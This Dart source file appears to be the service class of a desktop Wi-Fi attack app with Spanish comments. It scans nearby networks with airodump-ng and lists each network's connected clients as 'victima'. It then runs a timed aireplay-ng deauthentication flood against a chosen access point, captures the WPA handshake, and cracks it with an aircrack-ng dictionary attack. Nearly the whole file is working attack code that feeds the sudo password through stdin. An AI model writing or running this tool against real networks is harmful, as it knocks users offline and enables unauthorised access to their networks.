import 'dart:convert';
import 'dart:async';
import 'dart:math';
import 'dart:io';

enum ScannerStatus {
  idle,
  preparing,
  authenticating,
  scanning,
  cracking,
  error,
}

class WifiScannerServices {
  static final WifiScannerServices _instance = WifiScannerServices._internal();
  factory WifiScannerServices() => _instance;
  WifiScannerServices._internal();

  // --- CONTROLADORES DE STREAMS ---
  final _dataController =
      StreamController<List<Map<String, String>>>.broadcast();
  final _stateController = StreamController<ScannerStatus>.broadcast();
  final _logController = StreamController<String>.broadcast();
  final _targetDetailController =
      StreamController<Map<String, dynamic>>.broadcast();
  final _handshakeController = StreamController<bool>.broadcast();
  final _timerController = StreamController<int>.broadcast();
  final _estadoAtaqueController = StreamController<String>.broadcast();
  final _progresoController = StreamController<String>.broadcast();

  // Getters para la UI
  Stream<List<Map<String, String>>> get scanStream => _dataController.stream;
  Stream<ScannerStatus> get stateStream => _stateController.stream;
  Stream<String> get logStream => _logController.stream;
  Stream<Map<String, dynamic>> get targetDetailStream =>
      _targetDetailController.stream;
  Stream<bool> get handshakeStream => _handshakeController.stream;
  Stream<int> get timerStream => _timerController.stream;
  Stream<String> get estadoAtaqueStream => _estadoAtaqueController.stream;
  Stream<String> get progresoStream => _progresoController.stream;

  List<Map<String, String>> redesActuales = [];
  Process? _process;
  Process? _procesoAtaque;
  Timer? _updateTimer;
  Timer? _attackTimer;
  Timer? _handshakeCheckTimer;
  String? interfazDetectada;
  String? bssidObjetivo;
  bool _handshakeConfirmado = false;
  List<String> _logBuffer = [];
  bool _logDebounceActive = false;
  Timer? _logDebounceTimer;

  // ============ MÉTODOS PRIVADOS ============

  void _emitirLog(
    String msg, {
    bool esError = false,
    bool esImportante = false,
  }) {
    // Filtra logs muy frecuentes que causan parpadeo
    if (msg.contains("CH") && msg.contains("MB") && !esImportante) {
      return; // Omite updates frecuentes de airodump
    }

    final ahora = DateTime.now();
    final timestamp =
        "${ahora.hour.toString().padLeft(2, '0')}:"
        "${ahora.minute.toString().padLeft(2, '0')}:"
        "${ahora.second.toString().padLeft(2, '0')}";

    String logLine = "[$timestamp] $msg";

    // Limita el tamaño del log para evitar sobrecarga
    _logBuffer.add(logLine);
    if (_logBuffer.length > 100) {
      _logBuffer.removeAt(0);
    }

    // Emite solo cada 200ms para evitar parpadeo
    if (!_logDebounceActive) {
      _logDebounceActive = true;
      Future.delayed(const Duration(milliseconds: 200), () {
        _logController.add(_logBuffer.join('\n'));
        _logDebounceActive = false;
      });
    }
  }

  void _actualizarProgreso(String mensaje) {
    _progresoController.add(mensaje);
    _emitirLog(mensaje);
  }

  void _actualizarEstado(String estado) {
    _estadoAtaqueController.add(estado);
  }

  // --- VALIDACIÓN Y FORMATEO DE BSSID ---
  bool _esBSSIDValido(String bssid) {
    final regex = RegExp(r'^([0-9A-Fa-f]{2}[:-]){5}([0-9A-Fa-f]{2})$');
    return regex.hasMatch(bssid);
  }

  String _formatearBSSID(String bssid) {
    bssid = bssid.trim().toUpperCase();

    // Si ya tiene formato, normalizar
    if (bssid.contains(':') || bssid.contains('-')) {
      bssid = bssid.replaceAll('-', ':').replaceAll(' ', '');
      if (RegExp(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}$').hasMatch(bssid)) {
        return bssid;
      }
    }

    // Si tiene 12 caracteres sin separadores
    if (bssid.length == 12 && RegExp(r'^[0-9A-F]{12}$').hasMatch(bssid)) {
      StringBuffer formatted = StringBuffer();
      for (int i = 0; i < 12; i += 2) {
        if (i > 0) formatted.write(':');
        formatted.write(bssid.substring(i, i + 2));
      }
      return formatted.toString();
    }

    return bssid;
  }

  // --- 1. DETECCIÓN Y ARRANQUE SEGURO ---
  Future<void> iniciarProcesosCompleto(String password) async {
    _stateController.add(ScannerStatus.preparing);
    _handshakeController.add(false);
    _actualizarEstado("INACTIVO");

    int validacion = await _ejecutarComandoSudo(password, ['id']);
    if (validacion != 0) {
      _emitirLog("❌ Error de Sudo: Contraseña incorrecta.");
      _stateController.add(ScannerStatus.error);
      return;
    }

    interfazDetectada = await _buscarInterfazMonitorReal(password);
    if (interfazDetectada == null) {
      _emitirLog("🛑 Error: No se detectó interfaz compatible.");
      return;
    }

    try {
      _emitirLog("📡 Escaneando en $interfazDetectada...");
      _actualizarProgreso("Iniciando escaneo de redes...");

      _process = await Process.start('sudo', [
        '-S',
        'stdbuf',
        '-oL',
        'airodump-ng',
        '--band',
        'abg',
        '--write-interval',
        '1',
        '--output-format',
        'csv,pcap',
        '-w',
        '/tmp/wifite_scan',
        interfazDetectada!,
      ]);

      _process!.stdin.writeln(password);

      _process!.stderr.transform(utf8.decoder).listen((data) {
        _procesarSalidaTerminal(data, "STDERR");
      });

      _process!.stdout.transform(utf8.decoder).listen((data) {
        _procesarSalidaTerminal(data, "STDOUT");
      });

      _updateTimer?.cancel();
      _updateTimer = Timer.periodic(const Duration(seconds: 2), (timer) {
        _leerArchivoCSV();
      });
    } catch (e) {
      _emitirLog("🛑 Error de conexión: $e");
    }
  }

  void _procesarSalidaTerminal(String data, String fuente) {
    if (data.trim().isEmpty) return;

    final lineas = data.split('\n');
    for (var linea in lineas) {
      if (linea.trim().isEmpty) continue;

      if (linea.length < 100) {
        _emitirLog(linea.trim());
      }

      if (bssidObjetivo != null && linea.contains(bssidObjetivo!)) {
        final lowerLinea = linea.toLowerCase();
        if (lowerLinea.contains("handshake") &&
            lowerLinea.contains(bssidObjetivo!.toLowerCase())) {
          _handshakeController.add(true);
          _actualizarEstado("HANDSHAKE_OK");
          _actualizarProgreso("✅ ¡HANDSHAKE CAPTURADO!");
        }
      }
    }
  }

  // --- 2. ATAQUE DEAUTH ESPECÍFICO POR BSSID ---
  Future<void> lanzarDeauth(String bssid, String password) async {
    //Resetear estado de handshake
    _handshakeConfirmado = false;
    _handshakeController.add(false);
    _actualizarEstado("INICIANDO ATAQUE");
    // Validar y formatear BSSID
    String bssidFormateado = _formatearBSSID(bssid);

    if (!_esBSSIDValido(bssidFormateado)) {
      _actualizarProgreso("❌ ERROR: BSSID inválido: $bssid");
      _actualizarProgreso("✅ Formato esperado: XX:XX:XX:XX:XX:XX");
      return;
    }

    bssidObjetivo = bssidFormateado;
    _actualizarEstado("INICIANDO");
    _actualizarProgreso("🎯 Iniciando ataque para: $bssidFormateado");

    var red = redesActuales.firstWhere(
      (r) => r['bssid'] == bssidFormateado,
      orElse: () => {'ch': '1', 'essid': 'Desconocido'},
    );

    String canal = red['ch'] ?? '1';
    String essid = red['essid'] ?? 'Desconocido';
    _actualizarProgreso("📡 Objetivo: $essid | Canal: $canal");

    try {
      _actualizarProgreso("🔧 Deteniendo procesos anteriores...");
      _procesoAtaque?.kill();
      _attackTimer?.cancel();
      _handshakeCheckTimer?.cancel(); // ✅ Cancelar timer anterior si existe
      _handshakeConfirmado = false; // ✅ Resetear estado

      String bssidLimpio = bssidFormateado.replaceAll(':', '');
      String nombreBase = '/tmp/wifite_${bssidLimpio}';

      _actualizarEstado("CAPTURANDO");
      _actualizarProgreso("📡 Iniciando captura específica...");

      _procesoAtaque = await Process.start('sudo', [
        '-S',
        'stdbuf',
        '-oL',
        'airodump-ng',
        '--channel',
        canal,
        '--bssid',
        bssidFormateado,
        '--write',
        nombreBase,
        '--output-format',
        'pcap',
        '--write-interval',
        '2',
        interfazDetectada!,
      ]);

      _procesoAtaque!.stdin.writeln(password);

      _procesoAtaque!.stderr.transform(utf8.decoder).listen((data) {
        _emitirLog("STDERR: $data");

        // Verifica handshake con patrones más flexibles
        final lowerData = data.toLowerCase();
        final containsBSSID = lowerData.contains(bssidFormateado.toLowerCase());
        final hasHandshake =
            lowerData.contains('handshake') ||
            lowerData.contains('wpa handshake') ||
            lowerData.contains('eapol');

        if (containsBSSID && hasHandshake) {
          _handshakeController.add(true);
          _actualizarEstado("HANDSHAKE_OK");
          _actualizarProgreso("✅ ¡HANDSHAKE CAPTURADO CONFIRMADO!");

          // Verificación adicional con aircrack-ng
          _verificarHandshakeConAircrack(bssidFormateado, password);
        }
      });

      _procesoAtaque!.stdout.transform(utf8.decoder).listen((data) {
        _emitirLog("CAPTURA: $data", esImportante: true);

        // DETECCIÓN MEJORADA DE HANDSHAKE
        final lines = data.split('\n');
        for (var line in lines) {
          if (line.contains(
            bssidFormateado.replaceAll(':', '').toLowerCase(),
          )) {
            if (line.toLowerCase().contains('handshake') ||
                line.toLowerCase().contains('wpa') ||
                line.toLowerCase().contains('eapol')) {
              _handshakeConfirmado = true;
              _handshakeController.add(true);
              _actualizarEstado("HANDSHAKE_OK");
              _actualizarProgreso("🎉 ¡HANDSHAKE CAPTURADO CONFIRMADO!");

              // Detiene timers innecesarios
              _handshakeCheckTimer?.cancel();
              _attackTimer?.cancel();

              // VERIFICACIÓN INMEDIATA
              _verificarCapEspecifico(bssidFormateado, password);
              break;
            }
          }
        }
      });

      _actualizarEstado("ATAQUE_ACTIVO");
      _actualizarProgreso("💥 Iniciando ataque DEAUTH...");

      var deauthProc = await Process.start('sudo', [
        '-S',
        'stdbuf',
        '-oL',
        'aireplay-ng',
        '--deauth',
        '10',
        '-a',
        bssidFormateado,
        interfazDetectada!,
      ]);

      deauthProc.stdin.writeln(password);

      // ==========  TIMER DE VERIFICACIÓN ==========
      _handshakeCheckTimer = Timer.periodic(const Duration(seconds: 10), (
        timer,
      ) async {
        if (_handshakeConfirmado) {
          timer.cancel();
          return;
        }

        await _verificarCapEspecifico(
          bssidFormateado,
          password,
        ); // ✅ Pasa password
      });

      int segundosRestantes = 600;
      _attackTimer?.cancel();
      _attackTimer = Timer.periodic(const Duration(seconds: 5), (timer) {
        // Cambiado a 5 segundos
        segundosRestantes -= 5;

        // Solo actualiza si cambió el minuto o cada 30 segundos
        if (segundosRestantes % 60 == 0 || segundosRestantes % 30 == 0) {
          _timerController.add(segundosRestantes);
          _actualizarProgreso(
            "⏰ Tiempo restante: ${segundosRestantes ~/ 60}:${segundosRestantes % 60}",
          );
        }

        if (segundosRestantes <= 0) {
          timer.cancel();
          deauthProc.kill();
          _procesoAtaque?.kill();
          _handshakeCheckTimer?.cancel();
          _actualizarProgreso("🛑 Tiempo de ataque finalizado");
          _actualizarEstado("COMPLETADO");
          _timerController.add(0);
        }
      });

      deauthProc.stdout.transform(utf8.decoder).listen((data) {
        if (data.contains("Sending")) {
          _actualizarProgreso("💥 Enviando paquetes Deauth...");
        }
      });

      _actualizarProgreso("🔥 ATAQUE ACTIVO - Capturando tráfico específico");
      _actualizarProgreso("📁 Archivo: ${nombreBase}-01.cap");
    } catch (e) {
      _actualizarEstado("ERROR");
      _actualizarProgreso("❌ Error: $e");
    }
  }

  // Añade este método para verificación adicional
  Future<void> _verificarHandshakeConAircrack(
    String bssid,
    String password,
  ) async {
    try {
      _actualizarProgreso("🔍 Verificando handshake con aircrack-ng...");

      String bssidLimpio = bssid.replaceAll(':', '');
      String capPath = '/tmp/wifite_${bssidLimpio}-01.cap';

      // ✅ CORRECCIÓN: Usa Process.start en lugar de Process.run
      final proc = await Process.start('sudo', [
        '-S',
        'aircrack-ng',
        '-b',
        bssid,
        capPath,
      ]);

      // ✅ Escribe la contraseña en stdin
      proc.stdin.writeln(password);
      await proc.stdin.flush();

      // Lee la salida
      final output = await proc.stdout.transform(utf8.decoder).join();

      if (output.contains('(1 handshake)') ||
          output.contains('WPA (1 handshake)')) {
        _actualizarProgreso(
          "✅ VERIFICACIÓN EXITOSA: Handshake válido encontrado",
        );
        _handshakeController.add(true);
        _actualizarEstado("HANDSHAKE_OK");
      } else {
        _actualizarProgreso(
          "⚠️ Handshake detectado pero no verificado por aircrack",
        );
      }

      await proc.exitCode;
    } catch (e) {
      _emitirLog("Error en verificación: $e");
    }
  }

  // --- 3. DETENER ATAQUE MANUALMENTE ---
  Future<void> detenerAtaque() async {
    _actualizarProgreso("🏠 Restaurando sistema...");
    _actualizarEstado("INACTIVO");

    _procesoAtaque?.kill();
    _process?.kill();
    _attackTimer?.cancel();
    _updateTimer?.cancel();
    _handshakeCheckTimer?.cancel(); // ✅ Cancelar timer de verificación

    _handshakeConfirmado = false; // ✅ Resetear estado
    _handshakeController.add(false);
    _timerController.add(0);
  }

  // --- 4. CRACKING (AIRCRACK-NG) ---
  void iniciarCracking(
    String bssid,
    String diccionario,
    String passwordSudo, [
    String? capPath,
  ]) async {
    _stateController.add(ScannerStatus.cracking);

    String archivoCap = capPath ?? '/tmp/wifite_scan-01.cap';
    _actualizarProgreso("🔨 Iniciando Cracking...");
    _actualizarProgreso("📁 Usando archivo: $archivoCap");

    final proc = await Process.start('sudo', [
      '-S',
      'aircrack-ng',
      '-b',
      bssid,
      '-w',
      diccionario,
      archivoCap,
    ]);

    proc.stdin.writeln(passwordSudo);

    proc.stdout.transform(utf8.decoder).listen((data) {
      if (data.contains("KEY FOUND!")) {
        final key = data.split("KEY FOUND! [ ").last.split(" ]").first;
        _actualizarProgreso("✅ ¡CONTRASEÑA ENCONTRADA!: $key");
      }
      if (data.contains("Passphrase not in dictionary")) {
        _actualizarProgreso("❌ No encontrada en el diccionario.");
      }
    });
  }

  // --- 5. DIAGNÓSTICO COMPLETO ---
  Future<void> diagnosticoCompleto() async {
    _actualizarProgreso("=== DIAGNÓSTICO DEL SISTEMA ===");

    final sudoCheck = await Process.run('sudo', ['-n', 'true']);
    _actualizarProgreso(
      "Permisos sudo: ${sudoCheck.exitCode == 0 ? '✅ OK' : '❌ FALLÓ'}",
    );

    final tools = [
      'airodump-ng',
      'aireplay-ng',
      'aircrack-ng',
      'iwconfig',
      'iw',
    ];
    for (var tool in tools) {
      final which = await Process.run('which', [tool]);
      _actualizarProgreso(
        "$tool: ${which.exitCode == 0 ? '✅ Encontrado' : '❌ No encontrado'}",
      );
    }

    try {
      final iwconfig = await Process.run('iwconfig', []);
      final tieneMonitor = iwconfig.stdout.toString().contains('Mode:Monitor');
      _actualizarProgreso(
        "Interfaz monitor: ${tieneMonitor ? '✅ Activa' : '❌ Inactiva'}",
      );

      if (tieneMonitor) {
        final match = RegExp(
          r'^(\w+)\s+IEEE',
        ).firstMatch(iwconfig.stdout.toString());
        if (match != null) {
          interfazDetectada = match.group(1);
          _actualizarProgreso("Interfaz detectada: $interfazDetectada");
        }
      }
    } catch (e) {
      _actualizarProgreso("❌ Error verificando interfaz: $e");
    }

    _actualizarProgreso("=== FIN DIAGNÓSTICO ===");
  }

  Future<void> diagnosticoRedEspecifica(String bssid) async {
    String bssidFormateado = _formatearBSSID(bssid);
    _actualizarProgreso("=== DIAGNÓSTICO ESPECÍFICO ===");
    _actualizarProgreso("BSSID objetivo: $bssidFormateado");

    if (!_esBSSIDValido(bssidFormateado)) {
      _actualizarProgreso("❌ ERROR: BSSID inválido");
      return;
    }

    final red = redesActuales.firstWhere(
      (r) => r['bssid'] == bssidFormateado,
      orElse: () => {},
    );

    if (red.isNotEmpty) {
      _actualizarProgreso("📊 Datos en memoria:");
      _actualizarProgreso("  ESSID: ${red['essid']}");
      _actualizarProgreso("  Canal: ${red['ch']}");
      _actualizarProgreso("  Señal: -${red['pwr']} dBm");
      _actualizarProgreso("  Clientes: ${red['clientes']}");
    } else {
      _actualizarProgreso("⚠️ Red no encontrada en memoria");
    }

    String bssidLimpio = bssidFormateado.replaceAll(':', '');
    String capPath = '/tmp/wifite_${bssidLimpio}-01.cap';
    final capFile = File(capPath);

    if (await capFile.exists()) {
      final size = await capFile.length();
      _actualizarProgreso("📁 Archivo CAP específico: ${size} bytes");

      try {
        final result = await Process.run('aircrack-ng', [
          '-b',
          bssidFormateado,
          capPath,
        ]);
        final output = result.stdout.toString();

        if (output.contains("(1 handshake)")) {
          _actualizarProgreso("✅ ¡HANDSHAKE CONFIRMADO!");
          _handshakeController.add(true);
        } else if (output.contains("(0 handshake)")) {
          _actualizarProgreso("❌ No hay handshake aún");
        }
      } catch (e) {
        _actualizarProgreso("⚠️ Error verificando handshake: $e");
      }
    } else {
      _actualizarProgreso("❌ Archivo CAP específico no existe");
    }

    _actualizarProgreso("=== FIN DIAGNÓSTICO ===");
  }

  // --- 6. VERIFICAR ARCHIVO CAP ESPECÍFICO ---
  Future<void> _verificarCapEspecifico(String bssid, String password) async {
    String bssidFormateado = _formatearBSSID(bssid);
    String bssidLimpio = bssidFormateado.replaceAll(':', '');
    String capPath = '/tmp/wifite_${bssidLimpio}-01.cap';

    final capFile = File(capPath);
    if (await capFile.exists()) {
      try {
        // ✅ CORRECCIÓN: Usa Process.start en lugar de Process.run
        final proc = await Process.start('sudo', [
          '-S',
          'aircrack-ng',
          '-b',
          bssidFormateado,
          capPath,
        ]);

        // ✅ Escribe la contraseña en stdin
        proc.stdin.writeln(password);
        await proc.stdin.flush();

        final output = await proc.stdout.transform(utf8.decoder).join();

        if (output.contains('(1 handshake)')) {
          _handshakeConfirmado = true;
          _handshakeController.add(true);
          _actualizarEstado("HANDSHAKE_OK");
          _actualizarProgreso("✅ ¡HANDSHAKE VERIFICADO EN ARCHIVO CAP!");
        }

        await proc.exitCode;
      } catch (e) {
        _emitirLog("⚠️ Error verificando archivo CAP: $e");
      }
    }
  }

  // --- 7. LIMPIAR Y RESTAURAR ---
  Future<void> limpiarYRegresarAlHome(String password) async {
    _actualizarProgreso("🏠 Restaurando sistema...");
    _actualizarEstado("INACTIVO");

    _procesoAtaque?.kill();
    _process?.kill();
    _attackTimer?.cancel();
    _updateTimer?.cancel();

    _handshakeController.add(false);
    _timerController.add(0);

    if (interfazDetectada != null) {
      await Process.run('sudo', ['airmon-ng', 'stop', interfazDetectada!]);
      await Process.run('sudo', ['systemctl', 'restart', 'NetworkManager']);
    }

    _stateController.add(ScannerStatus.idle);
  }

  // --- 8. FUNCIONES AUXILIARES ---
  Future<String?> _buscarInterfazMonitorReal(String password) async {
    var result = await Process.run('iwconfig', []);
    String output = result.stdout.toString();

    if (output.contains("Mode:Monitor")) {
      RegExp regExp = RegExp(r'^([a-z0-9]+)\s+', multiLine: true);
      return regExp.firstMatch(output)?.group(1);
    }

    String base = await _obtenerInterfazBase();
    _actualizarProgreso("🔧 Activando modo monitor en $base...");

    var proc = await Process.start('sudo', ['-S', 'airmon-ng', 'start', base]);
    proc.stdin.writeln(password);
    await proc.exitCode;

    return "${base}mon";
  }

  Future<String> _obtenerInterfazBase() async {
    var result = await Process.run('iw', ['dev']);
    String out = result.stdout.toString();
    if (out.contains("wlan0")) return "wlan0";
    RegExp exp = RegExp(r'Interface (wlp[a-z0-9]+)');
    return exp.firstMatch(out)?.group(1) ?? "wlan0";
  }

  Future<void> _leerArchivoCSV() async {
    final file = File('/tmp/wifite_scan-01.csv');
    if (!await file.exists()) return;

    try {
      final contenido = await file.readAsString();
      final lineas = contenido.split('\n');
      bool leyendoClientes = false;
      Map<String, Set<String>> clientesPorRed = {};

      for (var linea in lineas) {
        if (linea.contains('Station MAC')) {
          leyendoClientes = true;
          continue;
        }

        if (!leyendoClientes) {
          if (linea.isEmpty || !linea.contains(',') || linea.contains('BSSID'))
            continue;

          final partes = linea.split(',');
          if (partes.length < 14) continue;

          final b = _formatearBSSID(partes[0].trim());

          int p = 0;
          try {
            String pwrStr = partes[8].trim();
            if (pwrStr.startsWith('-')) {
              p = int.tryParse(pwrStr.substring(1).trim()) ?? 100;
            } else {
              p = int.tryParse(pwrStr) ?? 100;
            }
          } catch (e) {
            p = 100;
          }

          final c = int.tryParse(partes[3].trim()) ?? 1;

          if (b == bssidObjetivo) {
            double distancia = _calcularDistancia(p, c);
            if (distancia < 0.1) distancia = 1.0;

            _targetDetailController.add({
              "pwr": p > 0 ? p : 65,
              "distancia": distancia,
              "velocidad": partes[4].trim().isEmpty ? "54" : partes[4].trim(),
            });
          }

          final idx = redesActuales.indexWhere((r) => r['bssid'] == b);
          if (idx != -1) {
            redesActuales[idx]['pwr'] = p.toString();
            redesActuales[idx]['ch'] = c.toString();
          } else {
            redesActuales.add({
              "ch": c.toString(),
              "pwr": p.toString(),
              "essid": partes[13].trim().isEmpty ? "Oculta" : partes[13].trim(),
              "bssid": b,
              "clientes": "0",
              "victima": "",
            });
          }
        } else {
          final p = linea.split(',');
          if (p.length < 6) continue;
          final m = p[0].trim();
          final r = p[5].trim();
          if (r.length > 5 && !m.contains("Station")) {
            final bssidCliente = _formatearBSSID(r);
            if (!clientesPorRed.containsKey(bssidCliente))
              clientesPorRed[bssidCliente] = {};
            clientesPorRed[bssidCliente]!.add(m);
          }
        }
      }

      for (var i = 0; i < redesActuales.length; i++) {
        String b = redesActuales[i]['bssid']!;
        if (clientesPorRed.containsKey(b)) {
          redesActuales[i]['clientes'] = clientesPorRed[b]!.length.toString();
          redesActuales[i]['victima'] = clientesPorRed[b]!.isNotEmpty
              ? clientesPorRed[b]!.first
              : "";
        }
      }

      redesActuales.sort((a, b) {
        int pwrA = int.tryParse(a['pwr']!) ?? 100;
        int pwrB = int.tryParse(b['pwr']!) ?? 100;
        return pwrA.compareTo(pwrB);
      });

      _dataController.add(List.from(redesActuales));
    } catch (e) {
      _emitirLog("❌ Error leyendo CSV: $e");
    }
  }

  double _calcularDistancia(int pwr, int canal) {
    if (pwr == 0) return 0.0;
    double freq = (canal <= 14) ? 2412.0 : 5000.0 + (canal * 5);
    return pow(
      10,
      (27.55 - (20 * log(freq) / ln10) + pwr.abs()) / 20.0,
    ).toDouble();
  }

  Future<int> _ejecutarComandoSudo(String pass, List<String> args) async {
    var proc = await Process.start('sudo', ['-S', ...args]);
    proc.stdin.writeln(pass);
    return await proc.exitCode;
  }
}
